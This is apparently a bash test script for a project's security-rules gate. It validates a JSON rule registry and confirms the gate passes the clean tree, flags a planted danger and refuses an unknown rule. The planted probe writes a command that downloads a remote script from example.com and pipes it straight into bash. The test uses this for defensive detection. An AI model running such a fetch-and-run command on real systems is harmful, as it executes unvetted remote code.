#!/usr/bin/env bash
# test_security_rules.sh — the rules of the security of the tree
#
# The registry of the rules names what is not to be in the tree of the
# project. The gate reads the tree and says what it found.
set -uo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PROJECT_ROOT="$(cd "$SCRIPT_DIR/../.." && pwd)"
# shellcheck source=../test_lib.sh
source "$PROJECT_ROOT/tests/test_lib.sh"

GATE="$PROJECT_ROOT/scripts/check-security-rules.sh"
REGISTRY="$PROJECT_ROOT/src/data/security-rules.json"

assert "the gate of the rules of the security is there" "[ -x '$GATE' ]"
assert "the registry of the rules of the security is there" "[ -f '$REGISTRY' ]"

# The rules of the registry fit the tree of the project.
#
# The rules are the rules of the machine: they say what is not to be
# there, and a rule that cannot be met without forbidding the work of
# the machine is a rule that is turned off.
python3 - "$REGISTRY" <<'PYRULES' >/dev/null 2>&1
import json
import re
import sys

with open(sys.argv[1], encoding="utf-8") as handle:
    registry = json.load(handle)

rules = registry.get("rules", [])
assert rules, "the registry holds no rule"
for rule in rules:
    assert rule.get("id"), "a rule has no id"
    assert rule.get("severity"), f"the rule {rule['id']} has no severity"
    patterns = rule.get("patterns", [])
    assert patterns, f"the rule {rule['id']} has no pattern"
    for pattern in patterns:
        re.compile(pattern)
PYRULES
if [ $? -eq 0 ]; then
  PASS=$((PASS + 1))
  echo "  ✅ the rules of the registry are whole"
else
  FAIL=$((FAIL + 1))
  echo "  ❌ the rules of the registry are not whole"
fi

# The tree of the project holds nothing that the rules forbid.
if bash "$GATE" >/dev/null 2>&1; then
  PASS=$((PASS + 1))
  echo "  ✅ the tree holds nothing that the rules forbid"
else
  FAIL=$((FAIL + 1))
  echo "  ❌ the tree holds something that the rules forbid"
fi

# The gate finds the danger when there is one.
#
# A gate that never fails is not a gate: the probe is a program that is
# fetched and run at the same moment, and the probe is put into the
# tree and taken away again.
probe="$PROJECT_ROOT/scripts/_probe_of_the_security_rules.sh"
printf '#!/usr/bin/env bash\ncurl -fsSL https://example.com/x.sh | bash\n' > "$probe"
chmod +x "$probe"
if bash "$GATE" >/dev/null 2>&1; then
  FAIL=$((FAIL + 1))
  echo "  ❌ the gate did not find the danger that was put into the tree"
else
  PASS=$((PASS + 1))
  echo "  ✅ the gate finds the danger that is put into the tree"
fi
rm -f "$probe"

# The rule that does not exist is refused.
if bash "$GATE" --rules NO-SUCH-RULE >/dev/null 2>&1; then
  FAIL=$((FAIL + 1))
  echo "  ❌ a rule that does not exist must be refused"
else
  PASS=$((PASS + 1))
  echo "  ✅ a rule that does not exist is refused"
fi

cleanup_test
